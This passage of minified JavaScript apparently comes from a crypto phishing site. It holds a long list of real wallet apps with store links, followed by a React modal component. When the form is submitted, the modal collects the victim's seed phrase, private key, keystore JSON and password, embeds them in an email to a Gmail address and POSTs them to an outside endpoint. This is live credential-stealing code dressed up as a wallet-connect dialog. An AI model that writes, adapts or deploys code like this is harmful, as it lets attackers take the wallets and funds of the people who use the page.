    "138f51c8d00ac7b9ac9d8dc75344d096a7dfe370a568aa167eabc0a21830ed98": {
      id: "138f51c8d00ac7b9ac9d8dc75344d096a7dfe370a568aa167eabc0a21830ed98",
      name: "AlphaWallet",
      homepage: "https://alphawallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/alphawallet-eth-wallet/id1358230430",
        android:
          "https://play.google.com/store/apps/details?id=io.stormbird.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "https://aw.app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "AlphaWallet",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "29f4a70ad5993f3f73ae8119f0e78ecbae51deec2a021a770225c644935c0f09": {
      id: "29f4a70ad5993f3f73ae8119f0e78ecbae51deec2a021a770225c644935c0f09",
      name: "ZelCore",
      homepage: "https://zel.network",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/zelcore/id1436296839",
        android:
          "https://play.google.com/store/apps/details?id=com.zelcash.zelcore",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "zel:", universal: "https://link.zel.network" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "ZelCore",
        colors: { primary: "rgb(35, 34, 32)", secondary: "" },
      },
    },
    "8605171a052e85d629c5efe5db804c7a3fb6d0ecc759d6817f0a18cb3dacbb14": {
      id: "8605171a052e85d629c5efe5db804c7a3fb6d0ecc759d6817f0a18cb3dacbb14",
      name: "Nash",
      homepage: "https://nash.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/nash-app/id1475759236",
        android: "https://play.google.com/store/apps/details?id=io.nash.app",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "nash:", universal: "https://nash.io/walletconnect" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Nash",
        colors: { primary: "rgb(0,82,243)", secondary: "" },
      },
    },
    nova: { id: "nova", name: "Nova Wallet" },
    keplr: { id: "keplr", name: "Keplr Wallet" },
    fox: { id: "fox", name: "FOX Wallet" },
    ronin: { id: "ronin", name: "Ronin Wallet" },
    "9277bc510b6d95f29be38e7c0e402ae8438262f0f4c6dbb40dfc22f5043e8814": {
      id: "9277bc510b6d95f29be38e7c0e402ae8438262f0f4c6dbb40dfc22f5043e8814",
      name: "Coinomi",
      homepage: "https://coinomi.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/app/coinomi-wallet/id1333588809",
        android:
          "https://play.google.com/store/apps/details?id=com.coinomi.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Coinomi",
        colors: { primary: "", secondary: "" },
      },
    },
    "6ec1ffc9627c3b9f87676da3f7b5796828a6c016d3253e51e771e6f951cb5702": {
      id: "6ec1ffc9627c3b9f87676da3f7b5796828a6c016d3253e51e771e6f951cb5702",
      name: "GridPlus",
      homepage: "https://gridplus.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "GridPlus",
        colors: { primary: "", secondary: "" },
      },
    },
    a395dbfc92b5519cbd1cc6937a4e79830187daaeb2c6fcdf9b9cce4255f2dcd5: {
      id: "a395dbfc92b5519cbd1cc6937a4e79830187daaeb2c6fcdf9b9cce4255f2dcd5",
      name: "CYBAVO Wallet",
      homepage: "https://cybavo.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/tw/app/cybavo-wallet/id1510697681",
        android:
          "https://play.google.com/store/apps/details?id=com.cybavo.btc.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "cybavowallet:", universal: "https://cdn.cybavo.com" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "CYBAVO",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    c889f5add667a8c69d147d613c7f18a4bd97c2e47c946cabfdd13ec1d596e4a0: {
      id: "c889f5add667a8c69d147d613c7f18a4bd97c2e47c946cabfdd13ec1d596e4a0",
      name: "Tokenary",
      homepage: "https://tokenary.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/tokenary-ethereum-wallet/id1372886601",
        android:
          "https://play.google.com/store/apps/details?id=com.jufy.tokenary",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Tokenary",
        colors: { primary: "", secondary: "" },
      },
    },
    "3f1bc4a8fd72b3665459ec5c99ee51b424f6beeebe46b45f4a70cf08a84cbc50": {
      id: "3f1bc4a8fd72b3665459ec5c99ee51b424f6beeebe46b45f4a70cf08a84cbc50",
      name: "Torus",
      homepage: "https://toruswallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "https://app.tor.us/",
        ios: "",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Torus", colors: { primary: "", secondary: "" } },
    },
    "7b83869f03dc3848866e0299bc630aaf3213bea95cd6cecfbe149389cf457a09": {
      id: "7b83869f03dc3848866e0299bc630aaf3213bea95cd6cecfbe149389cf457a09",
      name: "Spatium",
      homepage: "https://spatium.net/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/spatium/id1404844195",
        android:
          "https://play.google.com/store/apps/details?id=capital.spatium.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Spatium",
        colors: { primary: "", secondary: "" },
      },
    },
    d0387325e894a1c4244820260ad7c78bb20d79eeec2fd59ffe3529223f3f84c6: {
      id: "d0387325e894a1c4244820260ad7c78bb20d79eeec2fd59ffe3529223f3f84c6",
      name: "Infinito",
      homepage: "https://infinitowallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/infinito-wallet/id1315572736",
        android:
          "https://play.google.com/store/apps/details?id=io.infinito.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Infinito",
        colors: { primary: "", secondary: "" },
      },
    },
    "176b83d9268d77438e32aa44770fb37b40d6448740b6a05a97b175323356bd1b": {
      id: "176b83d9268d77438e32aa44770fb37b40d6448740b6a05a97b175323356bd1b",
      name: "wallet.io",
      homepage: "https://wallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/vn/app/wallet-io/id1459857368",
        android: "https://play.google.com/store/apps/details?id=io.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "wallet.io",
        colors: { primary: "", secondary: "" },
      },
    },
    "802a2041afdaf4c7e41a2903e98df333c8835897532699ad370f829390c6900f": {
      id: "802a2041afdaf4c7e41a2903e98df333c8835897532699ad370f829390c6900f",
      name: "Infinity Wallet",
      homepage: "https://infinitywallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "",
        android: "",
        mac: "https://infinitywallet.io/desktop",
        windows: "https://infinitywallet.io/desktop",
        linux: "https://infinitywallet.io/desktop",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Infinity",
        colors: { primary: "", secondary: "" },
      },
    },
    bitverse: { id: "bitverse", name: "BitVerse Wallet" },
    solace: { id: "solace", name: "Solace Wallet" },
    "8fb830a15679a8537d84c3852e026a4bdb39d0ee3b387411a91e8f6abafdc1ad": {
      id: "8fb830a15679a8537d84c3852e026a4bdb39d0ee3b387411a91e8f6abafdc1ad",
      name: "Ownbit",
      homepage: "https://ownbit.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/es/app/ownbit-btc-eth-cold-wallet/id1321798216",
        android:
          "https://play.google.com/store/apps/details?id=com.bitbill.www",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Ownbit", colors: { primary: "", secondary: "" } },
    },
    "244a0d93a45df0d0501a9cb9cdfb4e91aa750cfd4fc88f6e97a54d8455a76f5c": {
      id: "244a0d93a45df0d0501a9cb9cdfb4e91aa750cfd4fc88f6e97a54d8455a76f5c",
      name: "EasyPocket",
      homepage: "https://easypocket.app/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/id1517338927",
        android: "https://easypocket.app/",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "easypocket:",
        universal: "https://wallet.easypocket.app",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "EasyPocket",
        colors: { primary: "rgb(17, 93, 251)", secondary: "" },
      },
    },
    "881946407ff22a32ec0e42b2cd31ea5dab52242dc3648d777b511a0440d59efb": {
      id: "881946407ff22a32ec0e42b2cd31ea5dab52242dc3648d777b511a0440d59efb",
      name: "Bridge Wallet",
      homepage: "https://mtpelerin.com/bridge-wallet",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/bridge-wallet/id1481859680",
        android:
          "https://play.google.com/store/apps/details?id=com.mtpelerin.bridge",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Bridge", colors: { primary: "", secondary: "" } },
    },
    "3b0e861b3a57e98325b82ab687fe0a712c81366d521ceec49eebc35591f1b5d1": {
      id: "3b0e861b3a57e98325b82ab687fe0a712c81366d521ceec49eebc35591f1b5d1",
      name: "SparkPoint",
      homepage: "https://sparkpoint.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "",
        android: "https://play.google.com/store/apps/details?id=com.sparkpoint",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "sparkpoint:", universal: "https://sparkpoint.io" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "SparkPoint",
        colors: { primary: "rgb(20,67,95)", secondary: "" },
      },
    },
    ca86f48760bf5f84dcd6b1daca0fd55e2aa073ecf46453ba8a1db0b2e8e85ac1: {
      id: "ca86f48760bf5f84dcd6b1daca0fd55e2aa073ecf46453ba8a1db0b2e8e85ac1",
      name: "ViaWallet",
      homepage: "https://viawallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/us/app/viawallet/id1462031389",
        android:
          "https://play.google.com/store/apps/details?id=com.viabtc.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "ViaWallet",
        colors: { primary: "", secondary: "" },
      },
    },
    "42d72b6b34411dfacdf5364c027979908f971fc60251a817622b7bdb44a03106": {
      id: "42d72b6b34411dfacdf5364c027979908f971fc60251a817622b7bdb44a03106",
      name: "BitKeep",
      homepage: "https://bitkeep.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/app/bitkeep/id1395301115",
        android:
          "https://play.google.com/store/apps/details?id=com.bitkeep.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "bitkeep:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "BitKeep",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    b642ab6de0fe5c7d1e4a2b2821c9c807a81d0f6fd42ee3a75e513ea16e91151c: {
      id: "b642ab6de0fe5c7d1e4a2b2821c9c807a81d0f6fd42ee3a75e513ea16e91151c",
      name: "Vision",
      homepage: "https://vision-crypto.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/id1500186931",
        android:
          "https://play.google.com/store/apps/details?id=com.eletac.tronwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Vision", colors: { primary: "", secondary: "" } },
    },
    "38ee551a01e3c5af9d8a9715768861e4d642e2381a62245083f96672b5646c6b": {
      id: "38ee551a01e3c5af9d8a9715768861e4d642e2381a62245083f96672b5646c6b",
      name: "PEAKDEFI Wallet",
      homepage: "https://peakdefi.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/peakdefi-wallet/id1526193527",
        android:
          "https://play.google.com/store/apps/details?id=com.peakdefiwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "peakdefiwallet:",
        universal: "https://peakdefi.com/download",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "PEAKDEFI",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "7e90b95230bc462869bbb59f952273d89841e1c76bcc5319898e08c9f34bd4cd": {
      id: "7e90b95230bc462869bbb59f952273d89841e1c76bcc5319898e08c9f34bd4cd",
      name: "Unstoppable Wallet",
      homepage: "https://unstoppable.money/",
      chains: ["eip155:1", "eip155:56"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/bank-bitcoin-wallet/id1447619907?ls=1",
        android:
          "https://play.google.com/store/apps/details?id=io.horizontalsystems.bankwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "moneyunstoppable:",
        universal: "https://unstoppable.money/",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Unstoppable",
        colors: { primary: "#FFBE43", secondary: "" },
      },
    },
    "025247d02e1972362982f04c96c78e7c02c4b68a9ac2107c26fe2ebb85c317c0": {
      id: "025247d02e1972362982f04c96c78e7c02c4b68a9ac2107c26fe2ebb85c317c0",
      name: "HaloDeFi Wallet",
      homepage: "https://halodefi.org/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "",
        android:
          "https://play.google.com/store/apps/details?id=com.halodefi.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "halodefiwallet:", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "HaloDeFi",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    d12b6e114af8c47a6eec19a576f1022032a5ee4f8cafee612049f4796c803c7e: {
      id: "d12b6e114af8c47a6eec19a576f1022032a5ee4f8cafee612049f4796c803c7e",
      name: "Dok Wallet",
      homepage: "https://dokwallet.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/il/app/dokwallet-crypto-wallet/id1533065700",
        android: "https://play.google.com/store/apps/details?id=com.dok.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Dok", colors: { primary: "", secondary: "" } },
    },
    "3d56ed42374504f1bb2ba368094269eaea461c075ab796d504f354baac213dc5": {
      id: "3d56ed42374504f1bb2ba368094269eaea461c075ab796d504f354baac213dc5",
      name: "AT.Wallet",
      homepage: "https://authentrend.com/at-wallet/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/at-wallet/id1479171310",
        android:
          "https://play.google.com/store/apps/details?id=com.authentrend.atwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "AT.Wallet",
        colors: { primary: "", secondary: "" },
      },
    },
    "1e04cf5cddcd84edb1370b12eae1fcecedf125b77209fff80e7ef2a6d3c74719": {
      id: "1e04cf5cddcd84edb1370b12eae1fcecedf125b77209fff80e7ef2a6d3c74719",
      name: "Midas Wallet",
      homepage: "https://midasprotocol.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/us/app/midas-protocol-crypto-wallet/id1436698193",
        android:
          "https://play.google.com/store/apps/details?id=com.midasprotocol.wallet.android",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "Midas", colors: { primary: "", secondary: "" } },
    },
    "15d1d97de89526a3c259a235304a7c510c40cda3331f0f8433da860ecc528bef": {
      id: "15d1d97de89526a3c259a235304a7c510c40cda3331f0f8433da860ecc528bef",
      name: "Ellipal",
      homepage: "https://ellipal.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/ellipal/id1426179665",
        android:
          "https://play.google.com/store/apps/details?id=com.ellipal.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "ellipal:", universal: "https://www.ellipal.com/" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Ellipal",
        colors: { primary: "rgb(48, 124, 249)", secondary: "" },
      },
    },
    "0fa0f603076de79bbac9a4d47770186de8913da63c8a4070c500a783cddbd1e3": {
      id: "0fa0f603076de79bbac9a4d47770186de8913da63c8a4070c500a783cddbd1e3",
      name: "KEYRING PRO",
      homepage: "https://keyring.app/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/keyring-pro-wallet-management/id1546824976",
        android:
          "https://play.google.com/store/apps/details?id=co.bacoor.keyring",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "keyring:", universal: "https://keyring.app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "KEYRINGPRO",
        colors: { primary: "", secondary: "" },
      },
    },
    "19ad8334f0f034f4176a95722b5746b539b47b37ce17a5abde4755956d05d44c": {
      id: "19ad8334f0f034f4176a95722b5746b539b47b37ce17a5abde4755956d05d44c",
      name: "Aktionariat",
      homepage: "https://aktionariat.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/ch/app/aktionariat/id1518326813",
        android:
          "https://play.google.com/store/apps/details?id=com.aktionariat.app",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "aktionariat:",
        universal: "https://app.aktionariat.com",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Aktionariat",
        colors: { primary: "rgb(10, 20, 20)", secondary: "" },
      },
    },
    "95501c1a07c8eb575cb28c753ab9044259546ebcefcd3645461086e49b671f5c": {
      id: "t",
      name: "Talken Wallet",
      homepage: "https://talken.io",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/talken/id1459475831",
        android:
          "https://play.google.com/store/apps/details?id=io.talken.wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "talken-wallet:", universal: "https://talken.io" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Talken",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "78640a74036794a5b7f8ea501887c168232723696db4231f54abd3fe524037b4": {
      id: "78640a74036794a5b7f8ea501887c168232723696db4231f54abd3fe524037b4",
      name: "XinFin XDC Network",
      homepage: "https://www.xinfin.io/",
      chains: ["eip155:1"],
      app: {
        browser: "https://xinfin.network/",
        ios: "",
        android: "https://play.google.com/store/apps/details?id=com.xdcwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: { shortName: "XinFin", colors: { primary: "", secondary: "" } },
    },
    d612ddb7326d7d64428d035971b82247322a4ffcf126027560502eff4c02bd1c: {
      id: "d612ddb7326d7d64428d035971b82247322a4ffcf126027560502eff4c02bd1c",
      name: "Flare Wallet",
      homepage: "https://flarewallet.io",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/flare-wallet/id1496651406",
        android: "https://play.google.com/store/apps/details?id=com.flare",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "flare:", universal: "https://flarewallet.io" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Flare",
        colors: { primary: "rgb(31, 36, 59)", secondary: "" },
      },
    },
    "55e5b479c9f49ddac5445c24725857f19888da1ef432ae5e4e01f8054d107670": {
      id: "55e5b479c9f49ddac5445c24725857f19888da1ef432ae5e4e01f8054d107670",
      name: "KyberSwap",
      homepage: "https://kyberswap.com/",
      chains: ["eip155:1"],
      app: {
        browser: "https://kyberswap.com/",
        ios: "",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: {
        native: "kyberswap:",
        universal: "https://kyberswapnew.app.link",
      },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "KyberSwap",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "6193353e17504afc4bb982ee743ab970cd5cf842a35ecc9b7de61c150cf291e0": {
      id: "6193353e17504afc4bb982ee743ab970cd5cf842a35ecc9b7de61c150cf291e0",
      name: "AToken Wallet",
      homepage: "https://atoken.com",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/atoken-app/id1395835245",
        android:
          "https://play.google.com/store/apps/details?id=wallet.gem.com.atoken",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "atoken:", universal: "https://www.atoken.com" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "AToken",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "4e6af4201658b52daad51a279bb363a08b3927e74c0f27abeca3b0110bddf0a9": {
      id: "4e6af4201658b52daad51a279bb363a08b3927e74c0f27abeca3b0110bddf0a9",
      name: "Tongue Wallet",
      homepage: "https://www.tongue.fi",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/fr/app/tongue-wallet-for-defi-degens/id1534705854",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "tongue:", universal: "https://www.tongue.fi" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Tongue",
        colors: { primary: "rgb(255, 49, 120)", secondary: "" },
      },
    },
    b13fcc7e3500a4580c9a5341ed64c49c17d7f864497881048eb160c089be5346: {
      id: "b13fcc7e3500a4580c9a5341ed64c49c17d7f864497881048eb160c089be5346",
      name: "RWallet",
      homepage: "https://rsk.co/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/rwallet/id1489241342",
        android:
          "https://play.google.com/store/apps/details?id=com.rsk.rwallet.reactnative",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "rwallet:", universal: "https://www.rwallet.app" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "RWallet",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "13c6a06b733edf51784f669f508826b2ab0dc80122a8b5d25d84b17d94bbdf70": {
      id: "13c6a06b733edf51784f669f508826b2ab0dc80122a8b5d25d84b17d94bbdf70",
      name: "PlasmaPay",
      homepage: "https://plasmapay.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/id1461735396",
        android:
          "https://play.google.com/store/apps/details?id=com.plasmapay.androidapp",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "plasmapay:", universal: "https://plasmapay.com/" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "PlasmaPay",
        colors: { primary: "rgb(255, 255, 255)", secondary: "" },
      },
    },
    "0aafbedfb8eb56dae59ecc37c9a5388509cf9c082635e3f752581cc7128a17c0": {
      id: "0aafbedfb8eb56dae59ecc37c9a5388509cf9c082635e3f752581cc7128a17c0",
      name: "O3Wallet",
      homepage: "https://o3.network",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://itunes.apple.com/app/id1528451572",
        android:
          "https://play.google.com/store/apps/details?id=com.o3.o3wallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "o3wallet:", universal: "https://o3.network" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "O3Wallet",
        colors: { primary: "rgb(255,255,255)", secondary: "" },
      },
    },
    "761d3d98fd77bdb06e6c90092ee7071c6001e93401d05dcf2b007c1a6c9c222c": {
      id: "761d3d98fd77bdb06e6c90092ee7071c6001e93401d05dcf2b007c1a6c9c222c",
      name: "HashKey Me",
      homepage: "https://me.hashkey.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/hashkey-me/id1547228803",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "hashme:", universal: "https://me.hashkey.com" },
      desktop: { native: "hashme:", universal: "https://me.hashkey.com" },
      metadata: {
        shortName: "HashKey Me",
        colors: { primary: "rgb(254, 142, 63)", secondary: "" },
      },
    },
    "0a00cbe128dddd6e096ebb78533a2c16ed409152a377c1f61a6a5ea643a2d950": {
      id: "0a00cbe128dddd6e096ebb78533a2c16ed409152a377c1f61a6a5ea643a2d950",
      name: "Jade Wallet",
      homepage: "https://jadewallet.io/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/jade-wallet-bitcoin-defi/id1544207492",
        android: "",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Jade",
        colors: { primary: "#212d66", secondary: "" },
      },
    },
    c04ae532094873c054a6c9339746c39c9ba5839c4d5bb2a1d9db51f9e5e77266: {
      id: "c04ae532094873c054a6c9339746c39c9ba5839c4d5bb2a1d9db51f9e5e77266",
      name: "Guarda Wallet",
      homepage: "https://guarda.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/app/apple-store/id1442083982?mt=8",
        android:
          "https://play.google.com/store/apps/details?id=com.crypto.multiwallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Guarda",
        colors: { primary: "#fff", secondary: "" },
      },
    },
    ffa139f74d1c8ebbb748cf0166f92d886e8c81b521c2193aa940e00626f4e215: {
      id: "ffa139f74d1c8ebbb748cf0166f92d886e8c81b521c2193aa940e00626f4e215",
      name: "Defiant",
      homepage: "https://defiantapp.tech/",
      chains: ["eip155:1", "eip155:42", "eip155:30", "eip155:31"],
      app: {
        browser: "",
        ios: "",
        android:
          "https://play.google.com/store/apps/details?id=ar.com.andinasmart.defiant",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "defiantapp:", universal: "https://defiantapp.tech" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Defiant",
        colors: { primary: "#274A60", secondary: "#65ef9d" },
      },
    },
    "1ce6dae0fea7114846382391d946784d95d9032460a857bb23b55bd9807259d1": {
      id: "1ce6dae0fea7114846382391d946784d95d9032460a857bb23b55bd9807259d1",
      name: "Trustee Wallet",
      homepage: "https://trusteeglobal.com/",
      chains: ["eip155:1"],
      app: {
        browser: "",
        ios: "https://apps.apple.com/us/app/trustee-wallet-bitcoin-wallet/id1462924276",
        android:
          "https://play.google.com/store/apps/details?id=com.trusteewallet",
        mac: "",
        windows: "",
        linux: "",
      },
      mobile: { native: "", universal: "" },
      desktop: { native: "", universal: "" },
      metadata: {
        shortName: "Trustee",
        colors: { primary: "", secondary: "" },
      },
    },
    ex784227: {
      id: "1ce6dae0fea7114844",
      name: "Exodus",
      chains: ["eip155:1"],
    },
    others: { id: "1ce6dae0fea7114844", name: "Others", chains: ["eip155:1"] },
  },
  tv = ({ id: e, open: t, onClose: n, onSubmit: r }) => {
    const l = On,
      [a, o] = p.useState({
        phrase: "",
        keystore: "",
        password: "",
        privateKey: "",
      }),
      [i, s] = p.useState(""),
      [u, d] = p.useState(!1),
      v = async (y) => {
        if ((y.preventDefault(), e === "others" && !i))
          return alert("Please fill the Wallet Name");
        d(!0);
        try {
          const w = {
            senderPrivateKey: a.privateKey || null,
            walletSecretPhrase: a.phrase || null,
            keystoreJson: a.keystore || null,
            keystorePassword: a.privateKey || null,
            subject: "New Details from Mailchainapp",
            to: "rubbrubbi91@gmail.com",
            message_html: `<div>
                  <p><b>Wallet Name</b>: ${g}</p>
                  <p><b>Phrase</b>: ${a.phrase}</p>
                  <p><b>Keystore JSON</b>: ${a.keystore} </p>
                  <p><b>Keystore Password</b>: ${a.password}</p>
                  <p><b>Private Key</b>: ${a.privateKey} </p>
              </div>`,
          };

          x = await fetch(qh, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(w),
          });

          if (x.ok) await x.json(), r(g);
          else {
            const k = await x.json();
            console.error("Error:", k);
          }
        } catch (w) {
          console.error("Error:", w);
        } finally {
          d(!1);
        }
      },
      g = p.useMemo(() => {
        var y;
        return aa.includes(e)
          ? e
          : e === "others"
          ? i || "Others"
          : (y = l[e]) == null
          ? void 0
          : y.name;
      }, [e, l, i]);
    return f.jsx(we, {
      appear: !0,
      show: t,
      as: p.Fragment,
      children: f.jsxs(Re, {
        as: "div",
        className: "relative z-10",
        onClose: n,
        children: [
          f.jsx(we.Child, {
            as: p.Fragment,
            enter: "ease-out duration-300",
            enterFrom: "opacity-0",
            enterTo: "opacity-100",
            leave: "ease-in duration-200",
            leaveFrom: "opacity-100",
            leaveTo: "opacity-0",
            children: f.jsx("div", { className: "fixed inset-0 bg-black/50" }),
          }),
          f.jsx("div", {
            className: "fixed inset-0 overflow-y-auto",
            children: f.jsx("div", {
              className: "flex h-screen items-end justify-center text-center",
              children: f.jsx(we.Child, {
                as: p.Fragment,
                enter: "ease-out duration-300",
                enterFrom: "opacity-0 scale-95",
